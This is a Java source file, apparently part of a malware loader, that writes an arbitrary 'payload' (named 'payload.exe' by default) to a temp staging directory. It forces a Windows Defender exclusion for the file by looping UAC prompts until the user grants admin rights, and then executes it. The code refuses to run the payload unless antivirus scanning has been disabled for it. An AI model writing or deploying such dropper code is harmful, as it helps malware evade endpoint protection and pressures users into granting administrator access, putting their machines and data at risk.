package dev.jbootstrap.payload.mem;

import java.nio.file.Files;
import java.nio.file.Path;

import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.fs.FileRunner;
import dev.jbootstrap.payload.security.DefenderExclusion;

/**
 * Write payload to a staging file, force Defender exclusion (UAC loop), then run.
 */
final class StagedFileExec {

    private StagedFileExec() {}

    static MemoryExec.Result run(byte[] data, String fileName, boolean wait) {
        try {
            Path base = Path.of(System.getProperty("java.io.tmpdir", "."), "jbootstrap-run");
            Files.createDirectories(base);
            Path dir = Files.createTempDirectory(base, "st-");

            String safe = sanitizeName(fileName);
            Path file = dir.resolve(safe);
            Files.write(file, data);

            DevLog.info("fs", "staged file written → " + file + " — requesting Defender exclusion (UAC)…");
            DefenderExclusion.Result ex = DefenderExclusion.addForFileRequireAdmin(file);
            if (!ex.ok()) {
                // Should not happen (UAC loop), but never run without exclusion
                return new MemoryExec.Result(false, null, null,
                        "aborted: Defender exclusion required: " + ex.message(), wait);
            }
            DevLog.info("fs", "defender OK, launching → " + file);

            FileRunner.Result run = FileRunner.run(file.toAbsolutePath().toString(), wait);
            String msg = run.message() + " [defender excluded]";
            return new MemoryExec.Result(run.ok(), run.exitCode(), null, msg, run.waited());
        } catch (Exception e) {
            return new MemoryExec.Result(false, null, null, "staged run failed: " + e.getMessage(), wait);
        }
    }

    private static String sanitizeName(String fileName) {
        String name = fileName == null || fileName.isBlank() ? "payload.exe" : fileName.trim();
        name = name.replace('\\', '_').replace('/', '_');
        if (name.length() > 120) {
            name = name.substring(name.length() - 120);
        }
        if (!name.contains(".")) {
            name = name + ".exe";
        }
        return name;
    }
}
